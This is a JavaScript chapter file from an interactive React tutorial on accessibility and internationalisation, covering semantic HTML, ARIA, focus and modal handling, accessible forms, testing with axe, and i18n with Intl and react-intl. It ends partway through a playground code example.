BOOK.add({
  id: 'accessibility', part: 15, order: 1, icon: '♿', minutes: 40,
  title: 'Accessibility & internationalisation',
  tagline: 'Semantic HTML, focus, keyboard, ARIA, live regions, contrast, testing with axe, and i18n done right.',
  summary: 'Accessibility (a11y) means that people who use a keyboard, a screen reader, zoom, voice control or a slow phone can <b>use your app as well as anyone else</b>. In React it is mostly <b>plain HTML done properly</b>: real buttons, real labels, real headings, and careful focus. Internationalisation (i18n) makes the same app work in many languages, number formats and reading directions.',
  analogy: 'Think of a building. Ramps, lifts, signs in big letters and doors that open both ways are not "extra features" for a few people. They help the parent with a pram, the delivery person and you with a broken leg. A real <code>&lt;button&gt;</code> is the ramp: it works for everyone without anyone asking. A clickable <code>&lt;div&gt;</code> is a staircase painted to look like a ramp.',
  points: [
    '<b>Use the right HTML element first.</b> <code>&lt;button&gt;</code>, <code>&lt;a href&gt;</code>, <code>&lt;label&gt;</code>, <code>&lt;nav&gt;</code>, <code>&lt;dialog&gt;</code> give keyboard support, roles and focus for free.',
    '<b>ARIA is a repair kit, not a paint.</b> The first rule of ARIA: if a native element does the job, use it. Bad ARIA is worse than no ARIA.',
    '<b>Focus is state you must manage.</b> When content appears, moves or disappears (modals, route changes), you decide where keyboard focus goes next.',
    '<b>Every control needs a name, a role and a state</b> that assistive technology can read: label text, <code>aria-expanded</code>, <code>aria-invalid</code>, and so on.',
    '<b>Contrast and size matter:</b> text needs 4.5:1 contrast (3:1 for large text and UI parts); never use colour as the only signal.',
    '<b>Automated tools find only part of the problems</b> (roughly a third to a half). Combine eslint-plugin-jsx-a11y, axe tests, and a 5-minute keyboard and screen-reader pass.',
    '<b>i18n:</b> never join strings by hand, use ICU messages for plurals, format dates and numbers with <code>Intl</code> (use <code>en-IN</code> for lakh/crore grouping), and use CSS logical properties so right-to-left layouts work.',
  ],
  read: [
    { h: 'Why it matters (and what "done" means)', p: `
      <p>About one in six people has some disability, and many more have a <i>temporary</i> one: a broken arm, bright sunlight on the screen, a noisy bus, a slow connection. Accessible apps also have better SEO, better test selectors and fewer "why can\'t I tap this?" bugs. Many countries, including India, have accessibility rules for public and government services, and large customers often ask for a conformance report.</p>
      <p>The yardstick is <b>WCAG</b> (Web Content Accessibility Guidelines), currently version 2.2. Target <b>level AA</b>. WCAG has four principles, remembered as <b>POUR</b>: <b>P</b>erceivable (can I see/hear it?), <b>O</b>perable (can I use it with a keyboard?), <b>U</b>nderstandable (is it clear, are errors explained?), <b>R</b>obust (does it work with assistive technology?).</p>
      <p class="note">React does not make an app accessible or inaccessible. It just renders HTML. If your JSX produces good HTML, you are accessible. The tricky bits are the things React encourages: custom widgets, dynamic content and client-side navigation.</p>` },
    { h: 'Semantic HTML first', p: `
      <p>The browser builds an <b>accessibility tree</b> from your DOM: for each element a <i>role</i> (button, link, heading), a <i>name</i> ("Add to cart") and a <i>state</i> (expanded, checked). Screen readers read this tree, not your pixels. Native elements fill it in correctly.</p>
      <table><tr><th>Instead of</th><th>Use</th><th>What you get for free</th></tr>
      <tr><td><code>&lt;div onClick&gt;</code></td><td><code>&lt;button type="button"&gt;</code></td><td>Tab focus, Enter and Space activate, role "button", disabled state</td></tr>
      <tr><td><code>&lt;span onClick&gt; go</code></td><td><code>&lt;a href="/cart"&gt;</code> (or router <code>&lt;Link&gt;</code>)</td><td>Open in new tab, copy link, role "link"</td></tr>
      <tr><td><code>&lt;div class="title"&gt;</code></td><td><code>&lt;h1&gt;</code>..<code>&lt;h6&gt;</code> in order</td><td>Heading navigation (screen reader users jump by headings)</td></tr>
      <tr><td>Placeholder as label</td><td><code>&lt;label htmlFor&gt;</code></td><td>A name for the input, bigger click target</td></tr>
      <tr><td><code>&lt;div&gt;</code> soup for layout</td><td><code>&lt;header&gt; &lt;nav&gt; &lt;main&gt; &lt;footer&gt;</code></td><td>Landmarks to jump between</td></tr>
      <tr><td>Fake table with divs</td><td><code>&lt;table&gt; &lt;th scope&gt;</code></td><td>Row/column announcements</td></tr></table>
<pre><code>// Bad: not focusable, no role, Enter/Space do nothing
&lt;div className="btn" onClick={save}&gt;Save&lt;/div&gt;

// Good: all of that for free
&lt;button type="button" onClick={save}&gt;Save&lt;/button&gt;

// Icon-only button needs a name
&lt;button type="button" aria-label="Close dialog" onClick={close}&gt;
  &lt;CloseIcon aria-hidden="true" /&gt;
&lt;/button&gt;

// One h1 per page; a skip link as the first focusable thing
&lt;a className="skip-link" href="#main"&gt;Skip to content&lt;/a&gt;
&lt;main id="main" tabIndex={-1}&gt;...&lt;/main&gt;</code></pre>
      <p>In JSX use <code>htmlFor</code> (not <code>for</code>), <code>tabIndex</code>, and keep <code>aria-*</code> and <code>role</code> in lower case.</p>` },
    { h: 'ARIA: when HTML is not enough', p: `
      <p>ARIA (Accessible Rich Internet Applications) attributes add roles, names and states to the accessibility tree. They change <b>what is announced</b>, never behaviour. Adding <code>role="button"</code> to a div does not make it focusable or respond to Enter. You must still build that.</p>
      <p><b>The five rules in plain words:</b> (1) use a native element if one exists, (2) do not change native meaning, (3) all custom controls work with the keyboard, (4) never hide a focusable element with <code>aria-hidden</code>, (5) every interactive element has an accessible name.</p>
      <table><tr><th>Attribute</th><th>Use</th></tr>
      <tr><td><code>aria-label</code> / <code>aria-labelledby</code></td><td>Name an element that has no visible text, or point to the text that names it</td></tr>
      <tr><td><code>aria-describedby</code></td><td>Extra help text or an error message linked to an input</td></tr>
      <tr><td><code>aria-expanded</code> + <code>aria-controls</code></td><td>Accordion, menu button, disclosure: is the panel open?</td></tr>
      <tr><td><code>aria-pressed</code> / <code>aria-checked</code> / <code>aria-selected</code></td><td>Toggle buttons, custom checkboxes, tabs</td></tr>
      <tr><td><code>aria-invalid</code> / <code>aria-required</code></td><td>Form validation state</td></tr>
      <tr><td><code>aria-current="page"</code></td><td>Current link in navigation (React Router <code>NavLink</code> sets it for you)</td></tr>
      <tr><td><code>aria-live</code>, <code>role="status"</code>, <code>role="alert"</code></td><td>Announce changes without moving focus</td></tr>
      <tr><td><code>aria-hidden="true"</code></td><td>Hide decorative icons from screen readers (never on focusable things)</td></tr></table>
<pre><code>function Disclosure({ title, children }) {
  const [open, setOpen] = useState(false);
  const id = useId();                       // unique, SSR-safe id
  return (
    &lt;div&gt;
      &lt;button type="button" aria-expanded={open} aria-controls={id}
              onClick={() =&gt; setOpen(o =&gt; !o)}&gt;
        {title}
      &lt;/button&gt;
      &lt;div id={id} hidden={!open}&gt;{children}&lt;/div&gt;
    &lt;/div&gt;
  );
}</code></pre>` },
    { h: 'Focus management', p: `
      <p>Keyboard focus is "where the user is". The browser moves it with Tab (in DOM order) and shows a focus ring. React apps break this in three ways: new content appears but focus stays behind; the focused element is removed (focus falls back to the page top); client-side route changes do not move focus at all, so a screen reader says nothing.</p>
      <ul>
        <li><b>Never remove the focus outline</b> (<code>outline: none</code>) without a visible replacement. Use <code>:focus-visible</code>.</li>
        <li><code>tabIndex={0}</code> puts an element in the tab order; <code>tabIndex={-1}</code> makes it focusable by code only (good for headings and <code>&lt;main&gt;</code>). <b>Never use a positive tabIndex.</b></li>
        <li>Move focus with a <b>ref</b>: <code>ref.current?.focus()</code> inside an effect or an event handler.</li>
        <li><b>Modals:</b> on open move focus inside, keep Tab inside (trap), close on Escape, and on close <b>return focus to the trigger</b>. The native <code>&lt;dialog&gt;</code> with <code>showModal()</code> does the trap, Escape and the backdrop for you, and makes the rest of the page inert.</li>
        <li><b>Route change:</b> after navigation, focus the new page\'s <code>&lt;h1&gt;</code> (or main) and update <code>document.title</code>. Frameworks such as Next.js announce route changes for you; with a plain SPA you do it yourself.</li>
        <li>The <code>inert</code> attribute (supported by all current browsers) makes a whole subtree unfocusable and unclickable, ideal for the page behind a custom modal. In React 19 <code>inert</code> is a proper boolean prop.</li>
      </ul>
<pre><code>function ConfirmDialog({ open, onClose, children }) {
  const ref = useRef(null);
  useEffect(() =&gt; {
    const d = ref.current;
    if (open &amp;&amp; !d.open) d.showModal();   // trap + Escape + inert background
    if (!open &amp;&amp; d.open) d.close();
  }, [open]);
  return (
    &lt;dialog ref={ref} onClose={onClose} aria-labelledby="dlg-title"&gt;
      &lt;h2 id="dlg-title"&gt;Delete this item?&lt;/h2&gt;
      {children}
      &lt;button type="button" onClick={onClose}&gt;Cancel&lt;/button&gt;
    &lt;/dialog&gt;
  );
}
// Native dialog returns focus to the previously focused element on close.</code></pre>` },
    { h: 'Keyboard navigation and custom widgets', p: `
      <p>Everything you can do with a mouse must work with a keyboard. Standard keys: <b>Tab / Shift+Tab</b> move between controls, <b>Enter</b> activates links and buttons, <b>Space</b> activates buttons and checkboxes, <b>Escape</b> closes popups, <b>arrow keys</b> move <i>inside</i> composite widgets (tabs, menus, radio groups, listboxes).</p>
      <p>Composite widgets use <b>roving tabindex</b>: the whole widget is one Tab stop; the active item has <code>tabIndex={0}</code>, the others <code>-1</code>, and arrow keys move which one is active and call <code>focus()</code>. <code>aria-activedescendant</code> is the alternative where focus stays on a container or input (combobox).</p>
<pre><code>function Tabs({ tabs }) {
  const [active, setActive] = useState(0);
  const refs = useRef([]);
  function onKeyDown(e) {
    let next = active;
    if (e.key === 'ArrowRight') next = (active + 1) % tabs.length;
    if (e.key === 'ArrowLeft') next = (active - 1 + tabs.length) % tabs.length;
    if (e.key === 'Home') next = 0;
    if (e.key === 'End') next = tabs.length - 1;
    if (next !== active) { e.preventDefault(); setActive(next); refs.current[next].focus(); }
  }
  return (
    &lt;div&gt;
      &lt;div role="tablist" onKeyDown={onKeyDown}&gt;
        {tabs.map((t, i) =&gt; (
          &lt;button key={t.id} role="tab" id={'tab-' + t.id} ref={el =&gt; (refs.current[i] = el)}
                  aria-selected={i === active} aria-controls={'panel-' + t.id}
                  tabIndex={i === active ? 0 : -1} onClick={() =&gt; setActive(i)}&gt;{t.label}&lt;/button&gt;
        ))}
      &lt;/div&gt;
      &lt;div role="tabpanel" id={'panel-' + tabs[active].id} aria-labelledby={'tab-' + tabs[active].id}&gt;
        {tabs[active].content}
      &lt;/div&gt;
    &lt;/div&gt;
  );
}</code></pre>
      <p class="note"><b>Practical advice:</b> do not hand-roll menus, comboboxes, date pickers and dialogs for production. Use a headless accessibility library: <b>Radix UI</b>, <b>React Aria Components</b>, <b>Headless UI</b> or <b>Ariakit</b>. They have been tested with real screen readers. shadcn/ui is built on Radix.</p>` },
    { h: 'Accessible forms, errors and live regions', p: `
      <p>A form is the most common place real users get stuck. Rules: every input has a visible <code>&lt;label&gt;</code> tied by <code>htmlFor</code>/<code>id</code> (use <code>useId</code> so ids never clash); put hints and errors in elements linked with <code>aria-describedby</code>; mark invalid fields with <code>aria-invalid</code>; use the right <code>type</code> and <code>autoComplete</code> (<code>email</code>, <code>tel</code>, <code>one-time-code</code>); and tell people what went wrong <b>in words</b>, near the field.</p>
<pre><code>function Field({ label, error, ...props }) {
  const id = useId();
  const errId = id + '-err';
  return (
    &lt;div&gt;
      &lt;label htmlFor={id}&gt;{label}&lt;/label&gt;
      &lt;input id={id} aria-invalid={!!error} aria-describedby={error ? errId : undefined} {...props} /&gt;
      {error &amp;&amp; &lt;p id={errId} role="alert"&gt;{error}&lt;/p&gt;}
    &lt;/div&gt;
  );
}</code></pre>
      <p><b>On submit with errors</b>, move focus to the first invalid field or to an error summary at the top (with links to each field). <b>Live regions</b> announce changes without moving focus: <code>role="status"</code> (polite: "3 items in cart", "Saved") and <code>role="alert"</code> (assertive: errors). The live region element must <b>exist in the DOM before</b> its text changes, so render an empty one at start and update its text. Do not announce every keystroke.</p>
      <p>Disabled buttons are tricky: a <code>disabled</code> button is skipped by Tab and its reason is invisible. Prefer leaving it enabled and showing a message on submit, or use <code>aria-disabled</code> with an explanation.</p>` },
    { h: 'Colour, motion, text size and touch targets', p: `
      <ul>
        <li><b>Contrast:</b> normal text at least <b>4.5:1</b> against its background; large text (about 24px, or 19px bold) and UI parts such as input borders and icons <b>3:1</b>. Check with browser DevTools or a contrast checker. Light grey placeholder text is the usual failure.</li>
        <li><b>Do not rely on colour alone.</b> A red border for an error also needs an icon and text. Charts need patterns, labels or direct values.</li>
        <li><b>Zoom and reflow:</b> the page must work at 200% zoom and at 320px width without horizontal scrolling. Use <code>rem</code>, not fixed <code>px</code> heights for text containers.</li>
        <li><b>Motion:</b> respect <code>@media (prefers-reduced-motion: reduce)</code>; avoid auto-playing carousels and flashing.</li>
        <li><b>Target size:</b> WCAG 2.2 asks for at least 24x24 CSS px (aim for 44px on mobile).</li>
        <li><b>Images:</b> meaningful images get <code>alt</code> text that says what they convey; decorative ones get <code>alt=""</code>. Videos need captions.</li>
        <li><b>Language:</b> set <code>&lt;html lang="en"&gt;</code> (or <code>hi</code>, <code>ta</code>) so screen readers pick the right voice; use <code>lang</code> on inline foreign phrases.</li>
      </ul>` },
    { h: 'Testing accessibility', p: `
      <p>Layer your checks:</p>
      <ol>
        <li><b>Lint while typing:</b> <code>eslint-plugin-jsx-a11y</code> flags missing alt, clickable divs, labels without controls.</li>
        <li><b>Component tests:</b> <code>vitest-axe</code> (or <code>jest-axe</code>) runs the axe engine on rendered output: <code>expect(await axe(container)).toHaveNoViolations()</code>. Also query by role in React Testing Library (<code>getByRole('button', {name: /save/i})</code>). If that query is hard, your accessibility is probably poor.</li>
        <li><b>End-to-end:</b> <code>@axe-core/playwright</code> on whole pages in CI; browser DevTools "Accessibility" tab and Lighthouse for quick checks.</li>
        <li><b>Manual, 5 minutes per feature:</b> unplug the mouse and use Tab/Shift+Tab/Enter/Space/Esc; zoom to 200%; try a screen reader: <b>NVDA</b> (free, Windows) with Firefox or Chrome, <b>VoiceOver</b> (macOS/iOS), <b>TalkBack</b> (Android).</li>
      </ol>
      <p class="note">Automated tools catch things like missing labels, bad contrast and invalid ARIA, but cannot judge whether alt text is meaningful or focus order makes sense. A clean axe run means "no obvious problems", not "accessible".</p>` },
    { h: 'Internationalisation (i18n): language, numbers, dates, direction', p: `
      <p><b>i18n</b> is making the app <i>able</i> to support many locales; <b>l10n</b> is providing one locale\'s content. India has 22 scheduled languages, so even "India only" apps often need English plus Hindi or a regional language.</p>
      <ul>
        <li><b>Libraries:</b> <b>react-intl</b> (FormatJS: <code>IntlProvider</code>, <code>useIntl</code>, <code>FormattedMessage</code>, ICU message syntax) or <b>i18next + react-i18next</b> (<code>useTranslation</code>, namespaces, lazy-loaded translation files, many plugins). Both are fine; react-intl follows ICU strictly, i18next has the bigger ecosystem. Next.js apps often use <b>next-intl</b>.</li>
        <li><b>Never build sentences by joining strings.</b> Word order differs by language. Use messages with placeholders and ICU plurals: <code>{count, plural, one {# item} other {# items}}</code>. Some languages have more than two plural forms.</li>
        <li><b>Format with <code>Intl</code>,</b> which is built into every browser: <code>new Intl.NumberFormat('en-IN', {style:'currency', currency:'INR'}).format(1234567)</code> gives "₹12,34,567.00" (lakh grouping). <code>Intl.DateTimeFormat</code>, <code>Intl.RelativeTimeFormat</code> ("2 days ago"), <code>Intl.PluralRules</code> and <code>Intl.ListFormat</code> cover most needs. Store dates in UTC (ISO strings) and format at the edge.</li>
        <li><b>Right-to-left (RTL)</b> languages (Arabic, Urdu, Hebrew): set <code>dir="rtl"</code> on <code>&lt;html&gt;</code>. Write CSS with <b>logical properties</b> (<code>margin-inline-start</code>, <code>padding-inline</code>, <code>text-align: start</code>, <code>inset-inline-end</code>) instead of left/right, and mirror directional icons (arrows) but not logos or media controls.</li>
        <li><b>Text expands:</b> German or Tamil can be 30% longer than English; do not use fixed-width buttons. Do not put text inside images. Test with a pseudo-locale.</li>
        <li><b>Fonts:</b> make sure your font has glyphs for Devanagari, Tamil, Telugu, etc. (Noto Sans families), and load only the subsets needed.</li>
      </ul>
<pre><code>// react-intl
&lt;IntlProvider locale={locale} messages={messages[locale]}&gt;
  &lt;App /&gt;
&lt;/IntlProvider&gt;

function CartBadge({ count, total }) {
  const intl = useIntl();
  return (
    &lt;p&gt;
      {intl.formatMessage({ id: 'cart.items', defaultMessage: '{count, plural, one {# item} other {# items}}' }, { count })}
      {' · '}{intl.formatNumber(total, { style: 'currency', currency: 'INR' })}
    &lt;/p&gt;
  );
}

// i18next
const { t, i18n } = useTranslation();
&lt;h1&gt;{t('home.title')}&lt;/h1&gt;
&lt;button onClick={() =&gt; i18n.changeLanguage('hi')}&gt;हिन्दी&lt;/button&gt;</code></pre>` },
  ],
  terms: [
    ['WCAG', 'Web Content Accessibility Guidelines. Version 2.2 has levels A, AA and AAA; most laws and contracts ask for AA.'],
    ['ARIA', 'Attributes (<code>role</code>, <code>aria-*</code>) that add meaning to the accessibility tree when plain HTML cannot express it.'],
    ['Accessibility tree', 'The browser\'s simplified view of the page (role, name, state) that screen readers and voice control use.'],
    ['Accessible name', 'The text assistive technology announces for a control: from its label, text content, <code>aria-label</code> or <code>aria-labelledby</code>.'],
    ['Landmark', 'A region such as <code>main</code>, <code>nav</code>, <code>header</code> that lets users jump around the page.'],
    ['Focus trap', 'Keeping Tab inside an open modal so keyboard users cannot wander into the page behind it.'],
    ['Roving tabindex', 'Pattern where a widget is one Tab stop and arrow keys move focus between its items by swapping <code>tabIndex</code> 0 / -1.'],
    ['Live region', 'An element (<code>aria-live</code>, <code>role="status"</code>, <code>role="alert"</code>) whose text changes are announced automatically.'],
    ['Skip link', 'First link on the page that jumps past repeated navigation to the main content.'],
    ['Contrast ratio', 'Brightness difference between text and background. AA needs 4.5:1 for normal text and 3:1 for large text and UI components.'],
    ['axe', 'An open-source accessibility rules engine (axe-core) used by jest-axe, vitest-axe, Playwright and browser extensions.'],
    ['i18n / l10n', 'Internationalisation (design for many locales) and localisation (adapt for one). The numbers count the letters in between.'],
    ['ICU message format', 'Syntax for translatable messages with placeholders, plurals and select, for example <code>{n, plural, one {# day} other {# days}}</code>.'],
    ['Intl', 'The JavaScript standard API for locale-aware formatting of numbers, dates, lists, plurals and relative times.'],
    ['Logical properties', 'CSS such as <code>margin-inline-start</code> that follow the writing direction, so the layout flips for RTL automatically.'],
  ],
  links: [
    ['React: Accessibility', 'https://react.dev/learn/accessibility'],
    ['WCAG 2.2 quick reference', 'https://www.w3.org/WAI/WCAG22/quickref/'],
    ['ARIA Authoring Practices (patterns)', 'https://www.w3.org/WAI/ARIA/apg/'],
    ['MDN: Accessibility', 'https://developer.mozilla.org/docs/Web/Accessibility'],
    ['axe-core', 'https://github.com/dequelabs/axe-core'],
    ['react-intl (FormatJS)', 'https://formatjs.github.io/docs/react-intl/'],
    ['react-i18next', 'https://react.i18next.com/'],
    ['MDN: Intl', 'https://developer.mozilla.org/docs/Web/JavaScript/Reference/Global_Objects/Intl'],
  ],

  // ---------------------------------------------------------------- live diagrams
  arch: [
    {
      id: 'keys', title: 'A key press, from keyboard to screen reader', vb: [360, 480],
      desc: 'A user presses Tab then Enter on an "Add to cart" control. The key goes through focus, the element, your handler, and then two outputs: the visible DOM and a live region that a screen reader announces. Try the scenarios to see what breaks when a part is missing.',
      normal: 'Normal day: every press reaches the handler, the page updates and the screen reader announces "Added to cart".',
      zones: [{ label: 'Browser + accessibility tree', x: 8, y: 76, w: 344, h: 396, tone: 'net' }],
      nodes: [
        { id: 'user', label: 'Keyboard user', sub: 'Tab, Enter, Space', icon: '⌨️', x: 180, y: 38, kind: 'source', rate: 1.2,
          info: { what: 'Someone who does not use a mouse: keyboard-only, switch device, or a screen reader user.', how: ['Moves focus with Tab', 'Activates with Enter or Space'], breaks: ['Anything that is not focusable is simply invisible to them'] } },
        { id: 'focus', label: 'Focus order', sub: 'DOM order + tabindex', icon: '🎯', x: 180, y: 118, conc: 6, cap: 9,
          info: { what: 'The browser decides what can receive focus: links, buttons, inputs, and anything with <code>tabIndex</code> 0.', how: ['Order follows the DOM, not the visual layout', 'Positive tabIndex breaks this: never use it'], breaks: ['CSS that reorders visually but not in the DOM'] } },
        { id: 'el', label: 'Button', sub: 'native element', icon: '🔘', x: 180, y: 198, conc: 6, cap: 9,
          info: { what: 'A real <code>&lt;button&gt;</code>: focusable, has a role and name, and turns Enter/Space into a click event.', how: ['Role "button", name from its text', 'Works with voice control ("click Add to cart")'], breaks: ['A <code>&lt;div onClick&gt;</code> here is not focusable, so the key press goes nowhere'] } },
        { id: 'handler', label: 'onClick', sub: 'React handler', icon: '⚙️', x: 180, y: 278, fanout: true, conc: 6, cap: 9,
          info: { what: 'Your event handler. It updates state (the cart) and sets the status message.', how: ['<code>setCart(...)</code> and <code>setStatus(\'Added to cart\')</code>'], breaks: ['Handler on mousedown only: keyboard never triggers it'] } },
        { id: 'ui', label: 'DOM update', sub: 'badge shows 3', icon: '🖥️', x: 90, y: 362, kind: 'store', conc: 8, cap: 20,
          info: { what: 'React commits the new cart count to the page. Sighted users see it.' } },
        { id: 'live', label: 'Live region', sub: 'role="status"', icon: '📣', x: 270, y: 362, conc: 6, cap: 12,
          info: { what: 'An always-present element whose text changes are announced by the screen reader without moving focus.', how: ['Render it empty at start', '<code>role="status"</code> = polite, <code>role="alert"</code> = assertive'], breaks: ['Creating the element at the same moment as the text: often not announced'] } },
        { id: 'sr', label: 'Screen reader', sub: 'NVDA / VoiceOver', icon: '🔊', x: 270, y: 432, kind: 'ext', conc: 2, cap: 4,
          info: { what: 'Reads the accessibility tree and live region updates aloud (speech) or to a braille display.', breaks: ['Too many announcements queue up and the user hears yesterday\'s news'] } },
      ],
      links: [
        { from: 'user', to: 'focus', label: 'Tab / Enter' },
        { from: 'focus', to: 'el' },
        { from: 'el', to: 'handler', label: 'click event' },
        { from: 'handler', to: 'ui' },
        { from: 'handler', to: 'live', label: 'status text' },
        { from: 'live', to: 'sr', label: 'announce' },
      ],
      scenarios: [
        { id: 'div', label: 'div instead of button', down: ['el'], desc: '<b>The control is a clickable div.</b> It is not in the tab order and does not react to Enter, so every key press is <b>dropped</b> (red). Mouse users never notice; keyboard users cannot add anything to the cart. Fix: use <code>&lt;button&gt;</code>.' },
        { id: 'nolive', label: 'No live region', down: ['live'], desc: '<b>The page updates but nothing is announced.</b> The visual badge changes (DOM update completes), but the live region is missing, so a screen reader user gets no feedback and clicks again. Add <code>role="status"</code>.' },
        { id: 'slowsr', label: 'Chatty announcements', slow: { sr: 0.15 }, load: 2, desc: '<b>The screen reader is busy.</b> If you announce on every tiny change, announcements queue and arrive late. Announce only meaningful results, and debounce.' },
        { id: 'fast', label: 'Power user ×3', load: 3, desc: 'A fast keyboard user (or a held key). Native buttons keep up easily. Check that your handler is idempotent and that the status message is not repeated needlessly.' },
      ],
    },
    {
      id: 'modal', title: 'Focus journey of a modal dialog', vb: [360, 480],
      desc: 'Opening a dialog is a small journey for keyboard focus: move in, stay in, leave, and come back to where you were. Each stop is something you (or the native &lt;dialog&gt;) must do. Break a stop and see what is lost.',
      normal: 'Normal: focus goes in, stays in, and returns to the trigger button.',
      zones: [{ label: 'Keyboard focus', x: 8, y: 76, w: 344, h: 396, tone: 'net' }],
      nodes: [
        { id: 'trig', label: 'Trigger', sub: 'Delete button', icon: '🗑️', x: 180, y: 38, kind: 'source', rate: 0.9,
          info: { what: 'The button the user pressed. Remember it: focus must come back here.', how: ['Native dialog remembers the previously focused element automatically', 'Custom modals: store it in a ref'] } },
        { id: 'open', label: 'Open dialog', sub: 'showModal()', icon: '🪟', x: 180, y: 118, conc: 4, cap: 8,
          info: { what: 'Renders the dialog and makes the page behind it inert.', how: ['<code>dialog.showModal()</code> or a portal + <code>inert</code> on the app root', '<code>aria-labelledby</code> points to the title'] } },
        { id: 'first', label: 'Focus inside', sub: 'first control', icon: '🎯', x: 180, y: 198, conc: 4, cap: 8,
          info: { what: 'Focus moves to the dialog title or the first control so the screen reader announces the dialog.', breaks: ['Focus stays on the trigger behind the overlay; Tab then walks the hidden page'] } },
        { id: 'trap', label: 'Tab trap', sub: 'stay inside', icon: '🔒', x: 180, y: 278, conc: 4, cap: 8,
          info: { what: 'Tab and Shift+Tab cycle inside the dialog.', how: ['Native dialog and <code>inert</code> do this for you', 'Libraries: Radix Dialog, React Aria, focus-trap-react'] } },
        { id: 'close', label: 'Esc / Close', sub: 'user leaves', icon: '✖️', x: 180, y: 358, conc: 4, cap: 8,
          info: { what: 'Escape closes the dialog; so does the Cancel button.', breaks: ['No Escape handler: keyboard users are trapped in a sealed room'] } },
        { id: 'ret', label: 'Return focus', sub: 'back to trigger', icon: '↩️', x: 180, y: 432, kind: 'store', conc: 6, cap: 12,
          info: { what: 'Focus goes back to the trigger so the user continues from where they were.', breaks: ['Focus lost to the top of the document: user must Tab through the whole page again'] } },
      ],
      links: [
        { from: 'trig', to: 'open', label: 'click' },
        { from: 'open', to: 'first' },
        { from: 'first', to: 'trap' },
        { from: 'trap', to: 'close' },
        { from: 'close', to: 'ret', label: 'restore' },
      ],
      scenarios: [
        { id: 'notrap', label: 'No focus trap', down: ['trap'], desc: '<b>No trap.</b> Tab escapes into the page behind the overlay; the journey cannot continue past this stop (dropped). In real life the user is lost in content they cannot see.' },
        { id: 'noesc', label: 'No Escape key', down: ['close'], desc: '<b>No way out with the keyboard.</b> Mouse users click the X, keyboard users are stuck. Native <code>&lt;dialog&gt;</code> handles Escape for you.' },
        { id: 'noreturn', label: 'Focus not returned', down: ['ret'], desc: '<b>Focus is lost on close.</b> The last step fails, so users restart from the top of the page every time. Store the trigger in a ref and call <code>focus()</code>.' },
      ],
    },
  ],

  flows: [
    {
      title: 'One keyboard press, end to end', diagram: 'keys',
      desc: 'Follow Tab and Enter through the browser, React and the screen reader.',
      steps: [
        { t: 'The user tabs to the button', links: ['user>focus', 'focus>el'], d: '<p>The browser walks the focusable elements in DOM order. When it lands on the button it draws the focus ring and tells the screen reader: "Add to cart, button".</p>', tip: 'Test with <code>Tab</code> only. If you cannot see where you are, the focus style is missing.' },
        { t: 'Enter or Space becomes a click', links: ['el>handler'], d: '<p>A native button turns Enter and Space into a normal <code>click</code> event, so your single <code>onClick</code> serves mouse, keyboard, touch, voice and switch devices.</p>', warn: 'A <code>div</code> with onClick receives no key events. Adding <code>onKeyDown</code> plus role plus tabIndex is re-implementing a button, badly.' },
        { t: 'The handler updates state', nodes: ['handler'], d: '<p>React batches <code>setCart</code> and <code>setStatus</code> and re-renders once.</p>' },
        { t: 'Visible result: DOM commit', links: ['handler>ui'], d: '<p>The cart badge changes for sighted users.</p>' },
        { t: 'Audible result: live region', links: ['handler>live', 'live>sr'], d: '<p>The status text inside <code>role="status"</code> changes. The browser exposes this to the accessibility API and the screen reader says "Added to cart" without moving focus.</p>', tip: 'Keep messages short and specific: "Added: Blue kettle. Cart has 3 items."' },
      ],
    },
    {
      title: 'A modal done right', diagram: 'modal',
      desc: 'The five focus moves every dialog needs.',
      steps: [
        { t: 'Remember the trigger', links: ['trig>open'], d: '<p>The user presses Delete. The dialog code must know which element had focus. Native <code>&lt;dialog&gt;</code> does this itself; custom code saves <code>document.activeElement</code> in a ref.</p>' },
        { t: 'Open and make the background inert', nodes: ['open'], d: '<p><code>showModal()</code> renders the dialog in the "top layer" and makes everything else inert: no clicks, no focus, hidden from screen readers.</p>' },
        { t: 'Move focus in', links: ['open>first'], d: '<p>Focus lands on the dialog (or its first control). The screen reader announces "Delete this item? dialog".</p>', tip: 'For a destructive confirm, focus the safe button (Cancel), not Delete.' },
        { t: 'Keep focus in', links: ['first>trap'], d: '<p>Tab cycles inside. Shift+Tab from the first control goes to the last.</p>' },
        { t: 'Escape closes', links: ['trap>close'], d: '<p>Escape and the Cancel button both close. Also close on backdrop click only if that is safe for your content.</p>' },
        { t: 'Return focus', links: ['close>ret'], d: '<p>Focus goes back to the Delete button. If that button was removed (the item was deleted), move focus to a sensible neighbour such as the list heading.</p>', warn: 'Focus on a removed element falls back to the page top. Always choose a new target when you delete the trigger.' },
      ],
    },
  ],

  // ---------------------------------------------------------------- playground
  playground: [
    {
      title: 'Button vs clickable div: try the keyboard',
      desc: 'Two "Like" controls. Click both with the mouse, then press <b>Tab</b> and <b>Enter</b>/<b>Space</b>. Only one is accessible. Then fix the div the hard way to see how much a button gives you for free.',
      try: ['Tab through the page: which control gets a focus ring?', 'Press Enter on each one. Check the console.', 'Uncomment the extra props on the div: you still need Space handling and a focus style.', 'Replace the div with a button and delete the extra code.'],
      code: `const { useState } = React;

function App() {
  const [a, setA] = useState(0);
  const [b, setB] = useState(0);
  const box = { padding: '8px 14px', border: '1px solid #888', borderRadius: 6, background: '#eef', cursor: 'pointer', display: 'inline-block' };
  return (
    <div style={{ fontFamily: 'sans-serif', display: 'grid', gap: 14 }}>
      <style>{'button:focus-visible, [tabindex]:focus-visible { outline: 3px solid #e67e00; outline-offset: 2px; }'}</style>
      <div>
        <button type="button" onClick={() => { setA(a + 1); console.log('button clicked'); }}>
          👍 Like (button): {a}
        </button>
      </div>
      <div>
        <div style={box}
          onClick={() => { setB(b + 1); console.log('div clicked'); }}
          // role="button"
          // tabIndex={0}
          // onKeyDown={e => { if (e.key === 'Enter') setB(b + 1); }}
        >
          👍 Like (div): {b}
        </div>
      </div>
      <p>Hint: the div is not focusable, so keyboard users cannot reach it.</p>
    </div>
  );
}`,
    },
    {
      title: 'Modal with focus in, trap and return',
      desc: 'A small hand-made dialog that does the four focus jobs: moves focus in, traps Tab, closes on Escape and returns focus to the trigger. Native <code>&lt;dialog&gt;</code> or Radix do this for you in production.',
      try: ['Open with the keyboard (Tab to the button, Enter). Where does focus go?', 'Press Tab repeatedly: it stays inside.', 'Press Escape, then notice focus is back on the trigger.', 'Remove the line that calls trigger.focus() and repeat.'],
      code: `const { useState, useRef, useEffect } = React;

function App() {
  const [open, setOpen] = useState(false);
  const triggerRef = useRef(null);
  const dialogRef = useRef(null);

  useEffect(() => {
    if (open) {
      const first = dialogRef.current.querySelector('button, input');
      first && first.focus();
    }
  }, [open]);

  function close() {
    setOpen(false);
